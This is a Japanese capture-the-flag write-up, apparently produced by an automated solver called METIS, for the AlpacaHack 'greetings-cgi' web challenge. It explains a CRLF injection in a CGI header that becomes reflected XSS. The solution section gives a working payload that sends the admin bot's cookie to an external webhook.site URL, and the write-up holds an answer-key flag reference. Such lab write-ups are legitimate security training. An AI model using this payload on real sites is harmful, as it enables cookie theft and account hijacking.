# Greetings CGI

| 項目 | 内容 |
| --- | --- |
| 大会 | AlpacaHack Daily |
| 問題番号 | greetings-cgi |
| カテゴリ | web |
| 配点 | 1 |
| 状態 | 解決済み（公式判定で正解: 2026-11-24 08:34 JST） |
| Flag | `⟦answer:alpacahack-daily/greetings-cgi.md#flag⟧` |
| Flag照合 | 公式判定で正解した文字列と一致 |
| タグ | web, cgi, crlf-injection, xss, admin-bot |
| 問題URL | https://alpacahack.com/daily/challenges/greetings-cgi |
| METIS run | `1dad7328f57248bc9cebea956e75da85` |

## 概要

Apache CGI (Python) が lang クエリを Content-Language ヘッダにそのまま出力するため CRLF injection が可能。Content-Type を text/html に上書きして本文に script を注入し、bot の cookie を取得する XSS に繋げる。

## 解析

greeting.cgi は parse_qs でデコードした lang を print(f'Content-Language: {lang}') で出力する。%0d%0a で改行が入り、Apache は CGI 出力のヘッダを解釈するため、任意ヘッダ追加と空行によるヘッダ終端、本文の差し替えが可能。Content-Type: text/html を後勝ちで上書きすれば反射型 XSS になる。FLAG は bot の非 HttpOnly cookie なので document.cookie で読める。アプリ内に書き込み・保存の経路が無いので、外部受信先（webhook.site）で受けた。

## 解法

?lang=en%0d%0aContent-Type:%20text/html%0d%0a%0d%0a<script>location='https://webhook.site/<id>?c='+encodeURIComponent(document.cookie)</script> を path として /api/report に送る。bot が CGI を開くと後勝ちの Content-Type: text/html で script が動き、webhook.site の request ログに FLAG cookie が届く。直接 GET して Content-Type が text/html になることを先に確認した。

## 使用したスクリプト

- [greetings-cgi-solver.py](files/greetings-cg/greetings-cgi-solver.py)

## 学び・再利用できる手法

- CGI のヘッダ出力に未検証入力を入れると CRLF injection で Content-Type 上書きと XSS が可能
- bot cookie の持ち出しにはアプリ内保存先か外部受信先が必要

- **CGI ヘッダ経由の CRLF injection で text/plain を text/html に変える**（web）: ヘッダ値に入る入力へ改行を混ぜ、Content-Type を上書きして空行以降に任意の本文を置く。
  - 適用条件: 入力が CGI などのヘッダ出力に未検証で入り、改行がデコードされる。

## METISの記録

- 期間: 2026-11-23 23:52 JST 〜 2026-11-24 08:34 JST
- 使用アクション数: 6（official_flag_submission_browser ×1, read_only_artifact_analysis ×5）
- 判定方式: official_browser_observed

### 提出履歴

| 時刻 | 判定 | 回数 |
| --- | --- | --- |
| 2026-11-24 08:34 JST | correct | 1 |

### 配布ファイル・取得データ

| ファイル | サイズ | SHA-256 |
| --- | --- | --- |
| 00-problem.html | 389,923 | `be9190fbd85b5421c5344bd7b8ddff1aac12aec03b6d688336fd1a805fc83e8e` |
| 01-00-greetings-cgi.tar.gz | 22,848 | `446d3a9ae7f741cf4817f3da3b0cd0c23fee4932b72c426fb23869125f155d88` |

<sub>METIS writeup — 更新: 2026-11-24 08:34 JST</sub>
